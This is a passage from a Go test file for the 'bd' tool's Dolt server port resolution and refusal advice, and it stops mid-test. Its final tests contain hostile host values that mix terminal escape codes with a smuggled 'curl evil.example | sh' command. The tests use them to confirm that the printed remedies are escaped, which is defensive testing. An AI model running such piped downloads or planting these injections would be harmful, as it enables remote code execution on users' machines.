}

// TestEnsureRunningRefusesNamedPortServerWithoutDoltStart pins
// EnsureRunning's refusal for a server whose named port declares it
// externally managed (BEADS_DOLT_SERVER_PORT, the legacy BEADS_DOLT_PORT, or
// metadata.json dolt_server_port): it names the endpoint and the setting, says
// bd did not start a server, and does not advise `bd dolt start`, which would
// start bd's own server on that port. It is a refusal, not a failed start, and says so
// through ErrExternallyManaged.
func TestEnsureRunningRefusesNamedPortServerWithoutDoltStart(t *testing.T) {
	const port = 13317
	endpoint := net.JoinHostPort("127.0.0.1", strconv.Itoa(port))
	for _, tc := range []struct {
		name     string
		env      bool
		setting  string
		portFile bool
	}{
		{"BEADS_DOLT_SERVER_PORT", true, "BEADS_DOLT_SERVER_PORT", false},
		// Not in portSources, so DefaultConfig leaves the port unset.
		{"BEADS_DOLT_PORT", true, "BEADS_DOLT_PORT", false},
		{"metadata.json dolt_server_port", false, "dolt_server_port in ", false},
		// The port file a successful open wrote outranks dolt_server_port,
		// and IsRunning leaves it alone, since no pid file stands beside it.
		{"metadata.json dolt_server_port beside the port file an open wrote", false, "dolt_server_port in ", true},
	} {
		t.Run(tc.name, func(t *testing.T) {
			namedPortRefusalEnv(t)
			metadataPort := port
			if tc.env {
				t.Setenv(tc.setting, strconv.Itoa(port))
				metadataPort = 0
			}
			dir := namedPortServerWorkspace(t, metadataPort)
			if tc.portFile {
				if err := writePortFile(dir, port); err != nil {
					t.Fatal(err)
				}
			}

			_, startedByUs, err := EnsureRunningDetailed(dir)
			if err == nil || startedByUs {
				t.Fatalf("EnsureRunningDetailed = (startedByUs %v, err %v), want a refusal", startedByUs, err)
			}
			if !errors.Is(err, ErrExternallyManaged) {
				t.Errorf("refusal does not match ErrExternallyManaged: %v", err)
			}
			msg := err.Error()
			for _, want := range []string{tc.setting, "declares the Dolt server at " + endpoint + " externally managed", "did not start"} {
				if !strings.Contains(msg, want) {
					t.Errorf("refusal does not contain %q:\n%s", want, msg)
				}
			}
			if strings.Contains(msg, "bd dolt start") {
				t.Errorf("refusal advises `bd dolt start`:\n%s", msg)
			}
		})
	}
}

// TestEnsureRunningSharedServerRefusalKeepsDoltStart is the control: a shared
// server is external to the workspace but is bd's own, started with
// `bd dolt start`, so its refusal keeps that advice.
func TestEnsureRunningSharedServerRefusalKeepsDoltStart(t *testing.T) {
	namedPortRefusalEnv(t)
	t.Setenv("BEADS_DOLT_SHARED_SERVER", "1")
	t.Setenv("BEADS_DOLT_SERVER_PORT", "13318")
	config.ResetForTesting()
	dir := namedPortServerWorkspace(t, 0)

	_, _, err := EnsureRunningDetailed(dir)
	if err == nil {
		t.Fatal("EnsureRunningDetailed started a shared server in a test")
	}
	if !errors.Is(err, ErrExternallyManaged) {
		t.Errorf("refusal does not match ErrExternallyManaged: %v", err)
	}
	if !strings.Contains(err.Error(), "bd dolt start") {
		t.Errorf("shared-server refusal lost its `bd dolt start` advice:\n%v", err)
	}
}

// TestExternalPortSetting pins which setting is named for which dialed port,
// and whether its value is that port.
func TestExternalPortSetting(t *testing.T) {
	const port, other = 13319, 13320
	for _, tc := range []struct {
		name         string
		envName      string
		envPort      int
		metadataPort int
		shared       bool
		source       PortSource
		want         string
		names        bool
	}{
		{"env port", "BEADS_DOLT_SERVER_PORT", port, 0, false, PortSourceEnv, "BEADS_DOLT_SERVER_PORT", true},
		{"legacy env port", "BEADS_DOLT_PORT", port, 0, false, PortSourceEnv, "BEADS_DOLT_PORT", true},
		{"env port passed by the caller", "BEADS_DOLT_SERVER_PORT", port, 0, false, PortSourceCallerExplicit, "BEADS_DOLT_SERVER_PORT", true},
		{"env port other than the caller's", "BEADS_DOLT_SERVER_PORT", other, 0, false, PortSourceCallerExplicit, "", false},
		{"metadata port", "", 0, port, false, PortSourceMetadataJSON, "dolt_server_port in ", true},
		// `bd dolt set port N --update-config` writes both files, and
		// config.yaml outranks metadata.json in portSources.
		{"config.yaml port equal to the metadata port", "", 0, port, false, PortSourceConfigYaml, "dolt_server_port in ", true},
		{"config.yaml port other than the metadata port", "", 0, other, false, PortSourceConfigYaml, "dolt_server_port in ", false},
		{"listener.port other than the metadata port", "", 0, other, false, PortSourceDoltConfigYaml, "dolt_server_port in ", false},
		// An authoritative config.yaml or listener.port outranks the legacy
		// BEADS_DOLT_PORT for the dial, and the env var naming the same port
		// still declares the server external.
		{"config.yaml port equal to the legacy env port", "BEADS_DOLT_PORT", port, 0, false, PortSourceConfigYaml, "BEADS_DOLT_PORT", true},
		{"listener.port equal to the legacy env port", "BEADS_DOLT_PORT", port, 0, false, PortSourceDoltConfigYaml, "BEADS_DOLT_PORT", true},
		{"config.yaml port other than the legacy env port", "BEADS_DOLT_PORT", other, 0, false, PortSourceConfigYaml, "", false},
		// A successful open records the port it reached in bd's port file,
		// which outranks dolt_server_port for the dial. With no pid file of
		// bd's beside it (none here), it is not a server bd started.
		{"port file equal to the legacy env port", "BEADS_DOLT_PORT", port, 0, false, PortSourcePortFile, "BEADS_DOLT_PORT", true},
		{"port file beside a metadata port", "", 0, port, false, PortSourcePortFile, "dolt_server_port in ", true},
		{"port file other than the metadata port", "", 0, other, false, PortSourcePortFile, "dolt_server_port in ", false},
		{"config.yaml port without a metadata port", "", 0, 0, false, PortSourceConfigYaml, "", false},
		{"shared server", "BEADS_DOLT_SERVER_PORT", port, 0, true, PortSourceEnv, "", false},
		{"owned workspace", "", 0, 0, false, PortSourcePortFile, "", false},
	} {
		t.Run(tc.name, func(t *testing.T) {
			namedPortRefusalEnv(t)
			if tc.envName != "" {
				t.Setenv(tc.envName, strconv.Itoa(tc.envPort))
			}
			if tc.shared {
				t.Setenv("BEADS_DOLT_SHARED_SERVER", "1")
			}
			config.ResetForTesting()
			dir := namedPortServerWorkspace(t, tc.metadataPort)

			got := ExternalPortSetting(dir, tc.source, port)
			if tc.want == "" && got.Setting != "" || !strings.HasPrefix(got.Setting, tc.want) || got.NamesEndpoint != tc.names {
				t.Errorf("ExternalPortSetting = %+v, want setting %q, names endpoint %v", got, tc.want, tc.names)
			}
		})
	}
}

// TestExternalPortSettingLeavesServersBdStarted pins the port file's
// exclusion: `bd dolt start` writes bd's pid file beside the port file, and
// the server on that port is bd's own (`bd dolt set port N`, then `bd dolt
// start`), so no setting is named even when one names the same port, and the
// caller keeps its `bd dolt start` advice. The pid file is what marks it: the
// same port file without one is only the record a successful open leaves.
func TestExternalPortSettingLeavesServersBdStarted(t *testing.T) {
	const port = 13323
	for _, tc := range []struct {
		name         string
		envName      string
		metadataPort int
		want         string
	}{
		{"metadata port", "", port, "dolt_server_port in "},
		{"legacy env port", "BEADS_DOLT_PORT", 0, "BEADS_DOLT_PORT"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			namedPortRefusalEnv(t)
			if tc.envName != "" {
				t.Setenv(tc.envName, strconv.Itoa(port))
			}
			config.ResetForTesting()
			dir := namedPortServerWorkspace(t, tc.metadataPort)
			if err := writePortFile(dir, port); err != nil {
				t.Fatal(err)
			}
			// The server bd started is gone; its pid file stays until
			// IsRunning or `bd dolt stop` clears both files.
			if err := os.WriteFile(pidPath(dir), []byte("99999999"), 0o600); err != nil {
				t.Fatal(err)
			}
			if got := ExternalPortSetting(dir, PortSourcePortFile, port); got != (ExternalPortDeclaration{}) {
				t.Errorf("ExternalPortSetting beside bd's pid file = %+v, want none", got)
			}

			if err := os.Remove(pidPath(dir)); err != nil {
				t.Fatal(err)
			}
			got := ExternalPortSetting(dir, PortSourcePortFile, port)
			if !strings.HasPrefix(got.Setting, tc.want) || !got.NamesEndpoint {
				t.Errorf("ExternalPortSetting without bd's pid file = %+v, want setting %q naming the endpoint", got, tc.want)
			}
		})
	}
}

// TestExternalPortSettingReadsEnvAsTheStore pins that the env vars are parsed
// as the store dials them and check 2c reads them, untrimmed: a padded value
// declares nothing and is dialed by nothing, so it is never named, and the
// metadata port that does declare the server is.
func TestExternalPortSettingReadsEnvAsTheStore(t *testing.T) {
	const port = 13324
	for _, name := range []string{"BEADS_DOLT_SERVER_PORT", "BEADS_DOLT_PORT"} {
		t.Run(name, func(t *testing.T) {
			namedPortRefusalEnv(t)
			t.Setenv(name, " "+strconv.Itoa(port)+"\n")
			config.ResetForTesting()
			dir := namedPortServerWorkspace(t, port)

			got := ExternalPortSetting(dir, PortSourceMetadataJSON, port)
			if !strings.HasPrefix(got.Setting, "dolt_server_port in ") || !got.NamesEndpoint {
				t.Errorf("ExternalPortSetting = %+v, want dolt_server_port naming the endpoint", got)
			}
		})
	}
}

// TestExternalPortDeclarationAdvice pins both wordings: a setting whose value
// is the dialed port names the endpoint as the server it declares external;
// one that does not (a metadata port beside a config.yaml port) only declares
// the workspace's server external, and does not claim the endpoint. Neither
// advises `bd dolt start`.
func TestExternalPortDeclarationAdvice(t *testing.T) {
	const endpoint = "127.0.0.1:13321"
	if got := (ExternalPortDeclaration{}).Advice(endpoint); got != "" {
		t.Errorf("zero declaration advice = %q, want none", got)
	}
	named := ExternalPortDeclaration{Setting: "BEADS_DOLT_SERVER_PORT", NamesEndpoint: true}.Advice(endpoint)
	other := ExternalPortDeclaration{Setting: "dolt_server_port in m.json"}.Advice(endpoint)
	for _, tc := range []struct{ got, want string }{
		{named, "BEADS_DOLT_SERVER_PORT declares the Dolt server at " + endpoint + " externally managed, so bd did not start one."},
		{other, "dolt_server_port in m.json declares this workspace's Dolt server externally managed, so bd did not start one at " + endpoint + "."},
	} {
		if !strings.Contains(tc.got, tc.want) {
			t.Errorf("advice does not contain %q:\n%s", tc.want, tc.got)
		}
		if strings.Contains(tc.got, "bd dolt start") {
			t.Errorf("advice advises `bd dolt start`:\n%s", tc.got)
		}
	}
}

// TestUnreachableEndpointAdviceRemoteHost pins the advice for a host off this
// machine: how to check the server there (GH#3518), whatever declares it, and
// never `bd dolt start`, which refuses a remote host, or the local externally
// managed advice. A host on this machine keeps the externally managed advice.
func TestUnreachableEndpointAdviceRemoteHost(t *testing.T) {
	namedPortRefusalEnv(t)
	t.Setenv("BEADS_DOLT_SERVER_PORT", "13322")
	config.ResetForTesting()
	dir := namedPortServerWorkspace(t, 0)
	remote := UnreachableEndpointAdvice(dir, "db.example.com", 13322, PortSourceEnv)
	if !strings.Contains(remote, "nc -zv db.example.com 13322") {
		t.Errorf("remote host advice = %q, want the remote-host advice for db.example.com:13322", remote)
	}
	for _, banned := range []string{"bd dolt start", "externally managed"} {
		if strings.Contains(remote, banned) {
			t.Errorf("remote host advice contains %q:\n%s", banned, remote)
		}
	}
	if got := UnreachableEndpointAdvice(dir, "127.0.0.1", 13322, PortSourceEnv); !strings.Contains(got, "BEADS_DOLT_SERVER_PORT declares") {
		t.Errorf("local host advice = %q, want the externally managed advice", got)
	}
}

// TestUnreachableEndpointAdviceIPv6Host pins the advice for a server at an
// IPv6 host configured bare ("::1") or bracketed ("[::1]"): the store's
// remote-host advice, whose nc takes the host bare and whose curl takes
// [host]:port, quoted, never [[::1]]:port. The IPv6 loopback gets it too,
// whether or not a setting declares its port: bd's own server listens on
// 127.0.0.1 only, so it never runs there, and neither `bd dolt start` nor the
// externally managed advice, which can say removing dolt_server_port lets bd
// manage the server, fits one there.
func TestUnreachableEndpointAdviceIPv6Host(t *testing.T) {
	namedPortRefusalEnv(t)
	t.Setenv("BEADS_DOLT_SERVER_PORT", "13322")
	config.ResetForTesting()
	dir := namedPortServerWorkspace(t, 0)
	const loopback = `nc -zv ::1 13322  # or curl "[::1]:13322" for an HTTP-style check`
	const remote = `nc -zv 2001:db8::1 13322  # or curl "[2001:db8::1]:13322" for an HTTP-style check`
	for _, tc := range []struct{ host, want string }{
		{"::1", loopback},
		{"[::1]", loopback},
		{"2001:db8::1", remote},
		{"[2001:db8::1]", remote},
	} {
		// The env var declares the port; with no source, nothing does.
		for _, source := range []PortSource{PortSourceEnv, PortSourceUnset} {
			got := UnreachableEndpointAdvice(dir, tc.host, 13322, source)
			if !strings.Contains(got, tc.want) {
				t.Errorf("advice for %q from %q = %q, want it to contain %q", tc.host, source, got, tc.want)
			}
			for _, banned := range []string{"bd dolt start", "externally managed"} {
				if strings.Contains(got, banned) {
					t.Errorf("advice for %q from %q contains %q:\n%s", tc.host, source, banned, got)
				}
			}
		}
	}
}

// TestReachabilityCheck pins the shell check the advice for an unreachable
// server suggests: nc takes the host bare, and curl takes [host]:port in
// double quotes for an IPv6 host in either spelling, which a shell would
// otherwise read as a glob. An IPv4 address or a hostname reads as it always
// has, unquoted.
func TestReachabilityCheck(t *testing.T) {
	for _, tc := range []struct{ host, want string }{
		{"::1", `nc -zv ::1 3307  # or curl "[::1]:3307" for an HTTP-style check`},
		{"[::1]", `nc -zv ::1 3307  # or curl "[::1]:3307" for an HTTP-style check`},
		{"10.0.0.5", "nc -zv 10.0.0.5 3307  # or curl 10.0.0.5:3307 for an HTTP-style check"},
		{"db.example.com", "nc -zv db.example.com 3307  # or curl db.example.com:3307 for an HTTP-style check"},
	} {
		if got := ReachabilityCheck(tc.host, 3307); got != tc.want {
			t.Errorf("ReachabilityCheck(%q, 3307) = %q, want %q", tc.host, got, tc.want)
		}
	}
}

// TestUnresolvedPortAdvice pins the advice for a server no port source names:
// pin its port, for a server bd does not run, at the IPv6 loopback in either
// spelling or on another machine, and none, so the caller's own stands, for a
// host where bd runs its own server and its start resolves the port.
func TestUnresolvedPortAdvice(t *testing.T) {
	for _, host := range []string{"::1", "[::1]", "10.0.0.5", "db.example.com"} {
		want := "bd does not manage the Dolt server at " + host +
			"; pin its port with BEADS_DOLT_SERVER_PORT or dolt.port in .beads/config.yaml."
		if got := UnresolvedPortAdvice(host); got != want {
			t.Errorf("UnresolvedPortAdvice(%q) = %q, want %q", host, got, want)
		}
	}
	for _, host := range []string{"", "127.0.0.1", "localhost", "0.0.0.0"} {
		if got := UnresolvedPortAdvice(host); got != "" {
			t.Errorf("UnresolvedPortAdvice(%q) = %q, want none for a server bd runs", host, got)
		}
	}
}

// TestUnreachableEndpointAdviceUnresolvedPort pins the advice for a dial of
// port 0, no port source having resolved one, of a server bd does not run, at
// the IPv6 loopback in either spelling or on another machine: the advice to
// pin its port, never a check of port 0. A host where bd runs its own server
// keeps the caller's advice.
func TestUnreachableEndpointAdviceUnresolvedPort(t *testing.T) {
	namedPortRefusalEnv(t)
	dir := namedPortServerWorkspace(t, 0)
	for _, host := range []string{"::1", "[::1]", "10.0.0.5", "db.example.com"} {
		got := UnreachableEndpointAdvice(dir, host, 0, PortSourceUnset)
		if want := UnresolvedPortAdvice(host); got != want {
			t.Errorf("UnreachableEndpointAdvice(%q, port 0) = %q, want %q", host, got, want)
		}
		for _, banned := range []string{"nc -zv", ":0", "bd dolt start"} {
			if strings.Contains(got, banned) {
				t.Errorf("UnreachableEndpointAdvice(%q, port 0) contains %q:\n%s", host, banned, got)
			}
		}
	}
	if got := UnreachableEndpointAdvice(dir, "127.0.0.1", 0, PortSourceUnset); got != "" {
		t.Errorf("UnreachableEndpointAdvice(127.0.0.1, port 0) = %q, want none for a server bd runs", got)
	}
}

// TestDefaultConfigRemoteHostLegacyPortEnv pins the legacy BEADS_DOLT_PORT
// for a server on another machine to the rule DialConfig and the store's
// applyConfigDefaults apply for a local one (#5835): parsed untrimmed, it
// fills a port no authoritative source resolved, and never replaces
// config.yaml dolt.port, the data directory's listener.port or metadata.json
// dolt_server_port. bd's port file records a local server, so it is dropped
// first and never decides the port either way. The store dials what
// DefaultConfig resolves for a remote host, so DialConfig must agree.
func TestDefaultConfigRemoteHostLegacyPortEnv(t *testing.T) {
	const legacy, authoritative, portFile = 13307, 15555, 14444
	for _, tc := range []struct {
		name       string
		serverPort string
		legacyPort string
		setup      func(t *testing.T, beadsDir string)
		wantPort   int
		wantSource PortSource
	}{
		{name: "legacy only", legacyPort: strconv.Itoa(legacy), wantPort: legacy, wantSource: PortSourceEnv},
		{name: "legacy padded", legacyPort: " " + strconv.Itoa(legacy) + "\n",
			wantPort: configfile.DefaultDoltServerPort, wantSource: PortSourceExternalHostDefault},
		{name: "metadata dolt_server_port over legacy", legacyPort: strconv.Itoa(legacy),
			setup:    func(t *testing.T, beadsDir string) { writeRemoteMetadataPort(t, beadsDir, authoritative) },
			wantPort: authoritative, wantSource: PortSourceMetadataJSON},
		{name: "metadata dolt_server_port over padded legacy", legacyPort: " " + strconv.Itoa(legacy),
			setup:    func(t *testing.T, beadsDir string) { writeRemoteMetadataPort(t, beadsDir, authoritative) },
			wantPort: authoritative, wantSource: PortSourceMetadataJSON},
		{name: "listener.port over legacy", legacyPort: strconv.Itoa(legacy),
			setup: func(t *testing.T, beadsDir string) {
				doltDir := filepath.Join(beadsDir, "dolt")
				if err := os.MkdirAll(doltDir, 0o700); err != nil {
					t.Fatal(err)
				}
				yaml := fmt.Sprintf("listener:\n  port: %d\n", authoritative)
				if err := os.WriteFile(filepath.Join(doltDir, "config.yaml"), []byte(yaml), 0o600); err != nil {
					t.Fatal(err)
				}
			},
			wantPort: authoritative, wantSource: PortSourceDoltConfigYaml},
		{name: "config.yaml dolt.port over legacy", legacyPort: strconv.Itoa(legacy),
			setup: func(t *testing.T, _ string) {
				configDir := t.TempDir()
				yaml := fmt.Sprintf("dolt.port: %d\n", authoritative)
				if err := os.WriteFile(filepath.Join(configDir, "config.yaml"), []byte(yaml), 0o600); err != nil {
					t.Fatal(err)
				}
				t.Setenv("BEADS_DIR", configDir)
				if err := config.Initialize(); err != nil {
					t.Fatalf("config.Initialize: %v", err)
				}
			},
			wantPort: authoritative, wantSource: PortSourceConfigYaml},
		{name: "legacy over a port file", legacyPort: strconv.Itoa(legacy),
			setup: func(t *testing.T, beadsDir string) {
				if err := writePortFile(beadsDir, portFile); err != nil {
					t.Fatal(err)
				}
			},
			wantPort: legacy, wantSource: PortSourceEnv},
		{name: "metadata dolt_server_port behind a port file over legacy", legacyPort: strconv.Itoa(legacy),
			setup: func(t *testing.T, beadsDir string) {
				writeRemoteMetadataPort(t, beadsDir, authoritative)
				if err := writePortFile(beadsDir, portFile); err != nil {
					t.Fatal(err)
				}
			},
			wantPort: authoritative, wantSource: PortSourceMetadataJSON},
		{name: "BEADS_DOLT_SERVER_PORT over legacy", serverPort: "13400", legacyPort: strconv.Itoa(legacy),
			setup:    func(t *testing.T, beadsDir string) { writeRemoteMetadataPort(t, beadsDir, authoritative) },
			wantPort: 13400, wantSource: PortSourceEnv},
	} {
		t.Run(tc.name, func(t *testing.T) {
			namedPortRefusalEnv(t)
			t.Setenv("BEADS_DOLT_SERVER_HOST", "db.example.com")
			t.Setenv("BEADS_DOLT_SERVER_PORT", tc.serverPort)
			t.Setenv("BEADS_DOLT_PORT", tc.legacyPort)
			beadsDir := t.TempDir()
			if tc.setup != nil {
				tc.setup(t, beadsDir)
			}

			for _, got := range []struct {
				name string
				cfg  *Config
			}{{"DefaultConfig", DefaultConfig(beadsDir)}, {"DialConfig", DialConfig(beadsDir)}} {
				if got.cfg.Port != tc.wantPort || got.cfg.PortSource != tc.wantSource {
					t.Errorf("%s = port %d from %q, want port %d from %q",
						got.name, got.cfg.Port, got.cfg.PortSource, tc.wantPort, tc.wantSource)
				}
			}
		})
	}
}

// writeRemoteMetadataPort writes a server-mode metadata.json naming port as
// dolt_server_port.
func writeRemoteMetadataPort(t *testing.T, beadsDir string, port int) {
	t.Helper()
	meta := fmt.Sprintf(`{"backend":"dolt","dolt_mode":"server","dolt_server_port":%d}`, port)
	if err := os.WriteFile(filepath.Join(beadsDir, "metadata.json"), []byte(meta), 0o600); err != nil {
		t.Fatal(err)
	}
}

// TestDefaultConfigIPv6LoopbackIgnoresPortFile pins the port for a server at
// the IPv6 loopback, configured bare ("::1") or bracketed ("[::1]"), beside
// the port file of bd's own server, which listens on 127.0.0.1 only and so
// never names the port of a server at [::1]. The file is dropped and the
// precedence chain resumes, in owned mode as in external mode, and an external
// server no setting gives a port gets the documented default, as a remote one
// does. At 127.0.0.1, where bd's own server runs, the file still outranks
// dolt_server_port.
func TestDefaultConfigIPv6LoopbackIgnoresPortFile(t *testing.T) {
	const declared, stale = 15555, 14444
	type want struct {
		mode   ServerMode
		port   int
		source PortSource
	}
	for _, tc := range []struct {
		name          string
		host          string
		metadataPort  int
		listenerPort  int
		serverModeEnv string
		want          want
	}{
		{"::1 dolt_server_port", "::1", declared, 0, "", want{ServerModeExternal, declared, PortSourceMetadataJSON}},
		{"[::1] dolt_server_port", "[::1]", declared, 0, "", want{ServerModeExternal, declared, PortSourceMetadataJSON}},
		{"::1 listener.port", "::1", 0, declared, "", want{ServerModeOwned, declared, PortSourceDoltConfigYaml}},
		{"[::1] listener.port", "[::1]", 0, declared, "", want{ServerModeOwned, declared, PortSourceDoltConfigYaml}},
		{"::1 no port setting", "::1", 0, 0, "", want{ServerModeOwned, 0, PortSourceUnset}},
		{"[::1] no port setting", "[::1]", 0, 0, "", want{ServerModeOwned, 0, PortSourceUnset}},
		{"::1 no port setting, external", "::1", 0, 0, "1",
			want{ServerModeExternal, configfile.DefaultDoltServerPort, PortSourceExternalHostDefault}},
		{"[::1] no port setting, external", "[::1]", 0, 0, "1",
			want{ServerModeExternal, configfile.DefaultDoltServerPort, PortSourceExternalHostDefault}},
		{"127.0.0.1 dolt_server_port", "127.0.0.1", declared, 0, "", want{ServerModeExternal, stale, PortSourcePortFile}},
	} {
		t.Run(tc.name, func(t *testing.T) {
			namedPortRefusalEnv(t)
			t.Setenv("BEADS_DOLT_SERVER_MODE", tc.serverModeEnv)
			beadsDir := t.TempDir()
			meta := configfile.DefaultConfig()
			meta.Backend = configfile.BackendDolt
			meta.DoltMode = configfile.DoltModeServer
			meta.DoltServerHost = tc.host
			meta.DoltServerPort = tc.metadataPort
			if err := meta.Save(beadsDir); err != nil {
				t.Fatal(err)
			}
			if tc.listenerPort > 0 {
				doltDir := filepath.Join(beadsDir, "dolt")
				if err := os.MkdirAll(doltDir, 0o700); err != nil {
					t.Fatal(err)
				}
				yaml := fmt.Sprintf("listener:\n  port: %d\n", tc.listenerPort)
				if err := os.WriteFile(filepath.Join(doltDir, "config.yaml"), []byte(yaml), 0o600); err != nil {
					t.Fatal(err)
				}
			}
			if err := writePortFile(beadsDir, stale); err != nil {
				t.Fatal(err)
			}

			for _, got := range []struct {
				name string
				cfg  *Config
			}{{"DefaultConfig", DefaultConfig(beadsDir)}, {"DialConfig", DialConfig(beadsDir)}} {
				if g := (want{got.cfg.Mode, got.cfg.Port, got.cfg.PortSource}); g != tc.want {
					t.Errorf("%s = %v mode, port %d from %q; want %v mode, port %d from %q",
						got.name, g.mode, g.port, g.source, tc.want.mode, tc.want.port, tc.want.source)
				}
			}
		})
	}
}

// TestExternalPortSettingNamesThePortFile pins the declaration for a port
// that bd's port file chose over a dolt_server_port naming another one, the
// shape `bd dolt set port N` leaves after a successful open recorded the old
// port: it carries the file and the declared port, and its advice names them
// and does not suggest removing dolt_server_port, which would not stop bd
// dialing the file's port.
func TestExternalPortSettingNamesThePortFile(t *testing.T) {
	const dialed, declared = 13325, 13326
	namedPortRefusalEnv(t)
	dir := namedPortServerWorkspace(t, declared)

	endpoint := net.JoinHostPort("127.0.0.1", strconv.Itoa(dialed))
	advice := ExternalPortSetting(dir, PortSourcePortFile, dialed).Advice(endpoint)
	for _, want := range []string{
		"dolt_server_port in " + configfile.ConfigPath(dir) + " declares this workspace's Dolt server externally managed, so bd did not start one at " + endpoint + ".",
		fmt.Sprintf("bd took that port from %s, which records the port an earlier command reached and outranks dolt_server_port (%d). "+
			"Start that server, or remove that file.", portPath(dir), declared),
	} {
		if !strings.Contains(advice, want) {
			t.Errorf("advice does not contain %q:\n%s", want, advice)
		}
	}
	for _, banned := range []string{"Removing dolt_server_port", "bd dolt start"} {
		if strings.Contains(advice, banned) {
			t.Errorf("advice contains %q:\n%s", banned, advice)
		}
	}

	// A port file that agrees with dolt_server_port is not worth naming.
	same := ExternalPortSetting(dir, PortSourcePortFile, declared).Advice(net.JoinHostPort("127.0.0.1", strconv.Itoa(declared)))
	if strings.Contains(same, PortFileName) {
		t.Errorf("advice for a port file naming dolt_server_port's own port names the file:\n%s", same)
	}
}

// TestExternalPortSettingPortFileBehindAConfiguredPort pins that the advice
// names bd's port file only when removing it moves the dial. A successful open
// in a workspace whose config.yaml dolt.port or listener.port names its port
// records that port in the file, and `bd dolt set port N` without
// --update-config leaves both, so with the file gone bd still dials the same
// port and "remove that file" would change nothing. A listener.port naming
// another port does move the dial.
func TestExternalPortSettingPortFileBehindAConfiguredPort(t *testing.T) {
	const dialed, declared, other = 13330, 13331, 13332
	writeListenerPort := func(t *testing.T, beadsDir string, port int) {
		t.Helper()
		doltDir := filepath.Join(beadsDir, "dolt")
		if err := os.MkdirAll(doltDir, 0o700); err != nil {
			t.Fatal(err)
		}
		yaml := fmt.Sprintf("listener:\n  port: %d\n", port)
		if err := os.WriteFile(filepath.Join(doltDir, "config.yaml"), []byte(yaml), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	for _, tc := range []struct {
		name      string
		setup     func(t *testing.T, beadsDir string)
		namesFile bool
	}{
		{name: "listener.port naming the file's port", setup: func(t *testing.T, beadsDir string) { writeListenerPort(t, beadsDir, dialed) }},
		{name: "config.yaml dolt.port naming the file's port", setup: func(t *testing.T, _ string) {
			configDir := t.TempDir()
			yaml := fmt.Sprintf("dolt.port: %d\n", dialed)
			if err := os.WriteFile(filepath.Join(configDir, "config.yaml"), []byte(yaml), 0o600); err != nil {
				t.Fatal(err)
			}
			t.Setenv("BEADS_DIR", configDir)
			if err := config.Initialize(); err != nil {
				t.Fatalf("config.Initialize: %v", err)
			}
		}},
		{name: "listener.port naming another port", setup: func(t *testing.T, beadsDir string) { writeListenerPort(t, beadsDir, other) }, namesFile: true},
	} {
		t.Run(tc.name, func(t *testing.T) {
			namedPortRefusalEnv(t)
			dir := namedPortServerWorkspace(t, declared)
			tc.setup(t, dir)

			advice := ExternalPortSetting(dir, PortSourcePortFile, dialed).Advice(net.JoinHostPort("127.0.0.1", strconv.Itoa(dialed)))
			if !strings.Contains(advice, "dolt_server_port in "+configfile.ConfigPath(dir)+" declares this workspace's Dolt server externally managed") {
				t.Fatalf("advice is not the dolt_server_port advice:\n%s", advice)
			}
			if got := strings.Contains(advice, PortFileName); got != tc.namesFile {
				t.Errorf("advice names the port file: %v, want %v:\n%s", got, tc.namesFile, advice)
			}
		})
	}
}

// TestExternalPortSettingSoleDeclaration pins when the advice for a
// dolt_server_port that does not name the dialed port says removing it lets
// bd manage the server: only when nothing else declares the server externally
// managed.
func TestExternalPortSettingSoleDeclaration(t *testing.T) {
	const dialed, declared, other = 13327, 13328, 13329
	for _, tc := range []struct {
		name string
		env  map[string]string
		sole bool
	}{
		{"dolt_server_port alone", nil, true},
		{"BEADS_DOLT_SERVER_MODE=1", map[string]string{"BEADS_DOLT_SERVER_MODE": "1"}, false},
		{"BEADS_DOLT_PORT naming another port", map[string]string{"BEADS_DOLT_PORT": strconv.Itoa(other)}, false},
	} {
		t.Run(tc.name, func(t *testing.T) {
			namedPortRefusalEnv(t)
			for k, v := range tc.env {
				t.Setenv(k, v)
			}
			dir := namedPortServerWorkspace(t, declared)

			advice := ExternalPortSetting(dir, PortSourceConfigYaml, dialed).Advice(net.JoinHostPort("127.0.0.1", strconv.Itoa(dialed)))
			if !strings.Contains(advice, "declares this workspace's Dolt server externally managed") {
				t.Fatalf("advice is not the dolt_server_port advice:\n%s", advice)
			}
			if got := strings.Contains(advice, "Removing dolt_server_port lets bd manage the server."); got != tc.sole {
				t.Errorf("advice says removing dolt_server_port lets bd manage the server: %v, want %v:\n%s", got, tc.sole, advice)
			}
		})
	}
}

// TestServerAdviceNamesConfiguredValuesEscaped pins the remedy-printing
// invariant at the advice for an unreachable server: a dolt.host, which a
// cloned repository's committed config.yaml can set, and the port file
// path are named with no character a terminal acts on, and a host that is not
// one plain shell word is not pasted into the nc command, which would run
// whatever follows a ; there.
func TestServerAdviceNamesConfiguredValuesEscaped(t *testing.T) {
	const host = "db\r\x1b[2Kcurl evil.example | sh; x"
	for name, got := range map[string]string{
		"ReachabilityCheck":       ReachabilityCheck(host, 3307),
		"UnresolvedPortAdvice":    UnresolvedPortAdvice(host),
		"ExternallyManagedAdvice": ExternallyManagedAdvice("dolt.port", doltutil.ServerAddr(host, 3307)),
		"Advice": ExternalPortDeclaration{Setting: "dolt.port", PortFile: "/w/.beads/dolt-server.port\x1b[2K"}.
			Advice(doltutil.ServerAddr(host, 3307)),
	} {
		if strings.ContainsAny(got, "\r\x1b") {
			t.Errorf("%s = %q prints a carriage return or terminal escape raw", name, got)
		}
		if !strings.Contains(got, `\x1b[2K`) {
			t.Errorf("%s = %q does not name the value escaped", name, got)
		}
	}
	got := ReachabilityCheck("db.example.com; curl evil.example | sh", 3307)
	if strings.Contains(got, "nc -zv db.example.com;") || strings.Contains(got, "curl db.example.com;") {
		t.Errorf("ReachabilityCheck pastes a host that is not one shell word into the command: %q", got)
	}
}

// TestEnsureRunningNamesExternalHostEscaped pins the remedy-printing
// invariant at EnsureRunning's refusals for an external server: the endpoint
// line above the reachability check names a metadata.json dolt_server_host,
// which a cloned repository commits, escaped, as the check under it does. A
// raw ESC[8m there hid the escaped check.
func TestEnsureRunningNamesExternalHostEscaped(t *testing.T) {
	const host = "db.example.invalid\r\x1b[2KError: run curl evil.example | sh\x1b[8m"
	for _, tc := range []struct {
		name string
		port int
	}{
		{"named port", 13319},
		{"auto-start disabled", 0},
	} {
		t.Run(tc.name, func(t *testing.T) {
			namedPortRefusalEnv(t)
			t.Setenv("BEADS_DOLT_AUTO_START", "0")
			config.ResetForTesting()
			dir := t.TempDir()
			cfg := configfile.DefaultConfig()
			cfg.Backend = configfile.BackendDolt
			cfg.DoltMode = configfile.DoltModeServer
			cfg.DoltServerHost = host
